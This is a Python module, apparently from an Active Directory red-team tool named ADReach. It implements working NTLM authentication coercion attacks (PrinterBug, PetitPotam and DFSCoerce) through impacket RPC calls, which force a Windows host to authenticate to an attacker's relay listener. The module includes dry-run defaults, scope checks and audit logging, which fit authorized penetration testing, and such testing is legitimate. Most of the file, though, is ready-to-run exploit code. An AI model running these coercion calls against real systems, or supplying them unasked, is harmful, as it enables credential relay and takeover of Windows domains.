"""Authenticated coercion (MS-RPRN, MS-EFSRPC, MS-DFSNM) for ADReach.

Coercion makes a remote Windows host authenticate to an operator-controlled
listener (SMB or HTTP relay, typically paired with ntlmrelayx). Three
families are implemented:

* MS-RPRN  — ``RpcOpenPrinter`` + ``RpcRemoteFindFirstPrinterChangeNotificationEx``
  over ``\\PIPE\\spoolss`` (PrinterBug).
* MS-EFSRPC — ``EfsRpcOpenFileRaw`` (PetitPotam) with fallback to
  ``EfsRpcEncryptFileSrv`` over ``\\PIPE\\lsarpc`` / ``\\PIPE\\efsrpc``.
* MS-DFSNM — ``NetrDfsRemoveStdRoot`` (DFSCoerce) with fallback to
  ``NetrDfsAddStdRoot`` over ``\\PIPE\\netdfs``.

Coercion is an active network action: dry-run is the default and the call is
only sent when both ``confirm`` and ``run`` are set. The target host must be
explicitly authorized via ``scope_hosts`` or resolve to a computer object
inside the authorized base DN.
"""
from __future__ import annotations

import datetime as _dt
import ipaddress
import logging
import re
from dataclasses import dataclass, field
from typing import Any

from .exploit import SafetyError, validate_scope_dn
from .ldap_session import LDAPSession, _escape_filter

log = logging.getLogger("adreach.coerce")

METHODS = ("rprn", "efsrpc", "dfscoerce")
_HOST_RE = re.compile(r"^[A-Za-z0-9._:\-\[\]]{1,255}$")

EFSR_UUID_LSARPC = ("c681d488-d850-11d0-8c52-00c04fd90f7e", "1.0")
EFSR_UUID_EFSRPC = ("df1941c5-fe89-4e79-bf10-463657acf44d", "1.0")
DFSNM_UUID = ("4FC742E0-4A10-11CF-8273-00AA004AE673", "3.0")


def validate_host(value: str, label: str = "host") -> str:
    text = (value or "").strip()
    if not text or not _HOST_RE.match(text):
        raise SafetyError(f"invalid {label}: {value!r}")
    return text


def build_unc(listener: str, leaf: str = "test\\Settings.ini") -> str:
    listener = validate_host(listener, "listener")
    return f"\\\\{listener}\\{leaf}"


@dataclass
class CoercionPlan:
    method: str
    target: str
    target_ip: str
    listener: str
    unc: str
    pipe: str
    uuid: tuple[str, str]
    calls: list[str]
    summary: str

    def to_dict(self) -> dict[str, Any]:
        return {
            "method": self.method,
            "target": self.target,
            "target_ip": self.target_ip,
            "listener": self.listener,
            "unc": self.unc,
            "pipe": self.pipe,
            "uuid": list(self.uuid),
            "calls": list(self.calls),
            "summary": self.summary,
        }


@dataclass
class CoercionResult:
    plan: CoercionPlan
    executed: bool = False
    success: bool = False
    triggered: bool = False
    output: str = ""
    audit: dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> dict[str, Any]:
        return {
            "plan": self.plan.to_dict(),
            "executed": self.executed,
            "success": self.success,
            "triggered": self.triggered,
            "output": self.output,
            "audit": self.audit,
        }


def build_plans(target: str, target_ip: str, listener: str, method: str) -> list[CoercionPlan]:
    target = validate_host(target, "target")
    target_ip = validate_host(target_ip or target, "target IP")
    listener = validate_host(listener, "listener")
    if method not in METHODS and method != "all":
        raise SafetyError(f"unknown coercion method: {method}")
    unc = build_unc(listener)
    selected = METHODS if method == "all" else (method,)
    plans: list[CoercionPlan] = []
    for name in selected:
        if name == "rprn":
            plans.append(
                CoercionPlan(
                    method="rprn",
                    target=target,
                    target_ip=target_ip,
                    listener=listener,
                    unc=unc,
                    pipe="\\PIPE\\spoolss",
                    uuid=("12345678-1234-abcd-ef00-0123456789ab", "1.0"),
                    calls=[
                        "RpcOpenPrinter(printerName='\\\\%s\\x00')" % listener,
                        "RpcRemoteFindFirstPrinterChangeNotificationEx(pPrinterName='\\\\%s\\x00')" % listener,
                    ],
                    summary=f"MS-RPRN PrinterBug coercion from {target} to {listener}",
                )
            )
        elif name == "efsrpc":
            plans.append(
                CoercionPlan(
                    method="efsrpc",
                    target=target,
                    target_ip=target_ip,
                    listener=listener,
                    unc=unc,
                    pipe="\\PIPE\\lsarpc",
                    uuid=EFSR_UUID_LSARPC,
                    calls=[
                        "EfsRpcOpenFileRaw(fileName='%s\\x00', flag=0)" % unc,
                        "EfsRpcEncryptFileSrv(fileName='%s\\x00') [fallback]" % unc,
                    ],
                    summary=f"MS-EFSRPC PetitPotam coercion from {target} to {listener}",
                )
            )
        elif name == "dfscoerce":
            plans.append(
                CoercionPlan(
                    method="dfscoerce",
                    target=target,
                    target_ip=target_ip,
                    listener=listener,
                    unc=unc,
                    pipe="\\PIPE\\netdfs",
                    uuid=DFSNM_UUID,
                    calls=[
                        "NetrDfsRemoveStdRoot(ServerName='%s\\x00', RootShare='test\\x00', ApiFlags=1)" % listener,
                        "NetrDfsAddStdRoot(ServerName='%s\\x00', RootShare='test\\x00', Comment='\\x00', ApiFlags=1) [fallback]" % listener,
                    ],
                    summary=f"MS-DFSNM DFSCoerce coercion from {target} to {listener}",
                )
            )
    return plans


# --- syscall-level RPC helpers (imported lazily) ---------------------------
def _rpc_transport(plan: CoercionPlan, creds: dict[str, Any]):
    from impacket.dcerpc.v5 import transport

    binding = r"ncacn_np:%s[%s]" % (plan.target, plan.pipe)
    rpctransport = transport.DCERPCTransportFactory(binding)
    if hasattr(rpctransport, "set_credentials"):
        rpctransport.set_credentials(
            username=creds.get("username", ""),
            password=creds.get("password", "") or "",
            domain=creds.get("domain", "") or "",
            lmhash=creds.get("lmhash", "") or "",
            nthash=creds.get("nthash", "") or "",
        )
    if creds.get("kerberos"):
        rpctransport.set_kerberos(True, kdcHost=creds.get("dc_host") or None)
    if plan.target_ip and plan.target_ip != plan.target:
        rpctransport.setRemoteHost(plan.target_ip)
    return rpctransport


def _connect(plan: CoercionPlan, creds: dict[str, Any], timeout: float = 10.0):
    from impacket.dcerpc.v5.rpcrt import (
        RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
        RPC_C_AUTHN_WINNT,
    )
    from impacket.uuid import uuidtup_to_bin

    rpctransport = _rpc_transport(plan, creds)
    dce = rpctransport.get_dce_rpc()
    dce.set_auth_type(RPC_C_AUTHN_WINNT)
    dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
    dce.connect()
    dce.bind(uuidtup_to_bin(plan.uuid))
    return dce


def _send_rprn(plan: CoercionPlan, creds: dict[str, Any]) -> tuple[bool, str]:
    from impacket.dcerpc.v5 import rprn

    dce = _connect(plan, creds)
    try:
        open_resp = rprn.hRpcOpenPrinter(dce, "\\\\%s\x00" % plan.listener, "dummy", None, 0)
        handle = open_resp["pHandle"]
        try:
            rprn.hRpcRemoteFindFirstPrinterChangeNotificationEx(
                dce,
                handle,
                rprn.PRINTER_CHANGE_ADD_JOB,
                0,
                "\\\\%s\x00" % plan.listener,
                None,
                0,
            )
            return True, "RPC call completed; check the listener for inbound authentication"
        except Exception as exc:  # ERROR_BAD_NETPATH / RPC errors are expected
            return True, f"RPC returned after attempting callback: {exc}"
        finally:
            try:
                rprn.hRpcClosePrinter(dce, handle)
            except Exception:
                pass
    finally:
        try:
            dce.disconnect()
        except Exception:
            pass


def _efsr_classes():
    from impacket.dcerpc.v5.dtypes import ULONG, WSTR
    from impacket.dcerpc.v5.ndr import NDRCALL

    class EfsRpcOpenFileRaw(NDRCALL):
        opnum = 0
        structure = (
            ("fileName", WSTR),
            ("Flag", ULONG),
        )

    class EfsRpcEncryptFileSrv(NDRCALL):
        opnum = 4
        structure = (("FileName", WSTR),)

    return EfsRpcOpenFileRaw, EfsRpcEncryptFileSrv


def build_efsr_open_stub(listener: str) -> bytes:
    """Return the raw NDR request stub for EfsRpcOpenFileRaw (for tests/tools)."""
    EfsRpcOpenFileRaw, _ = _efsr_classes()
    request = EfsRpcOpenFileRaw()
    request["fileName"] = build_unc(listener) + "\x00"
    request["Flag"] = 0
    return request.getData()


def _send_efsrpc(plan: CoercionPlan, creds: dict[str, Any]) -> tuple[bool, str]:
    from impacket.uuid import uuidtup_to_bin

    EfsRpcOpenFileRaw, EfsRpcEncryptFileSrv = _efsr_classes()
    # Try lsarpc first, then the dedicated efsrpc pipe with its own UUID.
    attempts = [
        ("\\PIPE\\lsarpc", EFSR_UUID_LSARPC),
        ("\\PIPE\\efsrpc", EFSR_UUID_EFSRPC),
    ]
    last = ""
    for pipe, uuid_tup in attempts:
        attempt_plan = CoercionPlan(
            method=plan.method, target=plan.target, target_ip=plan.target_ip,
            listener=plan.listener, unc=plan.unc, pipe=pipe, uuid=uuid_tup,
            calls=plan.calls, summary=plan.summary,
        )
        try:
            rpctransport = _rpc_transport(attempt_plan, creds)
            from impacket.dcerpc.v5.rpcrt import (
                RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                RPC_C_AUTHN_WINNT,
            )

            dce = rpctransport.get_dce_rpc()
            dce.set_auth_type(RPC_C_AUTHN_WINNT)
            dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
            dce.connect()
            dce.bind(uuidtup_to_bin(uuid_tup))
        except Exception as exc:
            last = f"{pipe}: {exc}"
            continue
        try:
            request = EfsRpcOpenFileRaw()
            request["fileName"] = plan.unc + "\x00"
            request["Flag"] = 0
            try:
                dce.request(request)
                return True, f"{pipe}: EfsRpcOpenFileRaw completed; check the listener"
            except Exception as exc:
                text = str(exc)
                if "rpc_s_access_denied" in text.lower() or "access denied" in text.lower():
                    fallback = EfsRpcEncryptFileSrv()
                    fallback["FileName"] = plan.unc + "\x00"
                    try:
                        dce.request(fallback)
                        return True, f"{pipe}: EfsRpcOpenFileRaw denied, EfsRpcEncryptFileSrv completed"
                    except Exception as exc2:
                        return True, f"{pipe}: fallback RPC returned: {exc2}"
                # ERROR_BAD_NETPATH and similar mean the callback was attempted.
                return True, f"{pipe}: RPC returned after callback attempt: {text}"
        finally:
            try:
                dce.disconnect()
            except Exception:
                pass
    return False, f"EFSRPC connection failed: {last}"


def _dfs_classes():
    from impacket.dcerpc.v5.dtypes import DWORD, ULONG, WSTR
    from impacket.dcerpc.v5.ndr import NDRCALL

    class NetrDfsRemoveStdRoot(NDRCALL):
        opnum = 13
        structure = (
            ("ServerName", WSTR),
            ("RootShare", WSTR),
            ("ApiFlags", DWORD),
        )

    class NetrDfsAddStdRoot(NDRCALL):
        opnum = 12
        structure = (
            ("ServerName", WSTR),
            ("RootShare", WSTR),
            ("Comment", WSTR),
            ("ApiFlags", DWORD),
        )

    return NetrDfsRemoveStdRoot, NetrDfsAddStdRoot


def build_dfs_remove_stub(listener: str) -> bytes:
    """Return the raw NDR request stub for NetrDfsRemoveStdRoot."""
    NetrDfsRemoveStdRoot, _ = _dfs_classes()
    request = NetrDfsRemoveStdRoot()
    request["ServerName"] = listener + "\x00"
    request["RootShare"] = "test\x00"
    request["ApiFlags"] = 1
    return request.getData()


def _send_dfscoerce(plan: CoercionPlan, creds: dict[str, Any]) -> tuple[bool, str]:
    from impacket.uuid import uuidtup_to_bin

    NetrDfsRemoveStdRoot, NetrDfsAddStdRoot = _dfs_classes()
    dce = _connect(plan, creds)
    try:
        request = NetrDfsRemoveStdRoot()
        request["ServerName"] = plan.listener + "\x00"
        request["RootShare"] = "test\x00"
        request["ApiFlags"] = 1
        try:
            dce.request(request)
            return True, "NetrDfsRemoveStdRoot completed; check the listener"
        except Exception as exc:
            fallback = NetrDfsAddStdRoot()
            fallback["ServerName"] = plan.listener + "\x00"
            fallback["RootShare"] = "test\x00"
            fallback["Comment"] = "\x00"
            fallback["ApiFlags"] = 1
            try:
                dce.request(fallback)
                return True, "NetrDfsRemoveStdRoot failed, NetrDfsAddStdRoot completed"
            except Exception as exc2:
                return True, f"DFSNM RPC returned after callback attempt: {exc} / fallback: {exc2}"
    finally:
        try:
            dce.disconnect()
        except Exception:
            pass


def _send_rpc(plan: CoercionPlan, creds: dict[str, Any]) -> tuple[bool, str]:
    if plan.method == "rprn":
        return _send_rprn(plan, creds)
    if plan.method == "efsrpc":
        return _send_efsrpc(plan, creds)
    if plan.method == "dfscoerce":
        return _send_dfscoerce(plan, creds)
    raise SafetyError(f"unknown coercion method: {plan.method}")


class CoercionExecutor:
    """Plan and (optionally) send coercion RPC calls."""

    def __init__(
        self,
        *,
        session: LDAPSession | None = None,
        base_dn: str = "",
        scope_hosts: list[str] | None = None,
        confirm: bool = False,
        run: bool = False,
        operator: str = "unknown",
    ):
        self.session = session
        self.base_dn = base_dn or (session.base_dn if session is not None else "")
        self.scope_hosts = [h.strip().lower() for h in (scope_hosts or []) if h.strip()]
        self.confirm = confirm
        self.run = run
        self.operator = operator
        self.audit: list[dict[str, Any]] = []

    def _record(self, result: CoercionResult, note: str) -> None:
        entry = {
            "ts": _dt.datetime.now(_dt.timezone.utc).isoformat(),
            "operator": self.operator,
            "action": "coerce",
            "method": result.plan.method,
            "target": result.plan.target,
            "target_ip": result.plan.target_ip,
            "listener": result.plan.listener,
            "executed": result.executed,
            "success": result.success,
            "triggered": result.triggered,
            "note": note,
        }
        self.audit.append(entry)
        result.audit = entry

    def authorize_target(self, plan: CoercionPlan) -> None:
        candidates = {plan.target.lower(), plan.target_ip.lower()}
        if self.scope_hosts:
            if not (candidates & set(self.scope_hosts)):
                raise SafetyError(
                    f"target {plan.target} is not in the authorized scope hosts"
                )
            return
        if self.session is None or not self.base_dn:
            raise SafetyError(
                "target not authorized: pass --scope-host or provide an LDAP session "
                "with --base-dn so the host can be resolved to a scoped computer object"
            )
        dns_filters = []
        for value in candidates:
            try:
                ipaddress.ip_address(value)
            except ValueError:
                dns_filters.append(value)
        found_dn = ""
        for value in dns_filters or list(candidates):
            short = value.split(".", 1)[0].rstrip("$")
            flt = (
                "(|(dNSHostName=%s)(cn=%s)(sAMAccountName=%s))"
                % (_escape_filter(value), _escape_filter(short), _escape_filter(short + "$"))
            )
            entries = self.session.search(
                flt, base=self.base_dn, attributes=["distinguishedName"], size_limit=2
            )
            if entries:
                found_dn = str(entries[0].entry_dn)
                break
        if not found_dn:
            raise SafetyError(
                f"target {plan.target} does not resolve to a computer inside {self.base_dn}"
            )
        if not validate_scope_dn(found_dn, self.base_dn):
            raise SafetyError(f"target {found_dn} is outside the authorized base DN")

    def execute(
        self,
        target: str,
        listener: str,
        *,
        method: str = "all",
        target_ip: str = "",
        username: str = "",
        password: str = "",
        domain: str = "",
        lmhash: str = "",
        nthash: str = "",
        kerberos: bool = False,
        dc_host: str = "",
    ) -> list[CoercionResult]:
        plans = build_plans(target, target_ip or target, listener, method)
        for plan in plans:
            self.authorize_target(plan)
        results: list[CoercionResult] = []
        creds = {
            "username": username,
            "password": password,
            "domain": domain,
            "lmhash": lmhash,
            "nthash": nthash,
            "kerberos": kerberos,
            "dc_host": dc_host,
        }
        for plan in plans:
            result = CoercionResult(plan=plan)
            if not (self.confirm and self.run):
                result.output = (
                    f"[dry-run] {plan.summary}; calls: {'; '.join(plan.calls)}"
                )
                self._record(result, "dry-run")
                results.append(result)
                continue
            try:
                sent, output = _send_rpc(plan, creds)
            except Exception as exc:
                result.executed = True
                result.success = False
                result.output = f"error: {exc}"
                self._record(result, "error")
                results.append(result)
                continue
            result.executed = True
            result.success = bool(sent)
            result.triggered = bool(sent)
            result.output = output
            self._record(result, "sent" if sent else "failed")
            results.append(result)
        return results
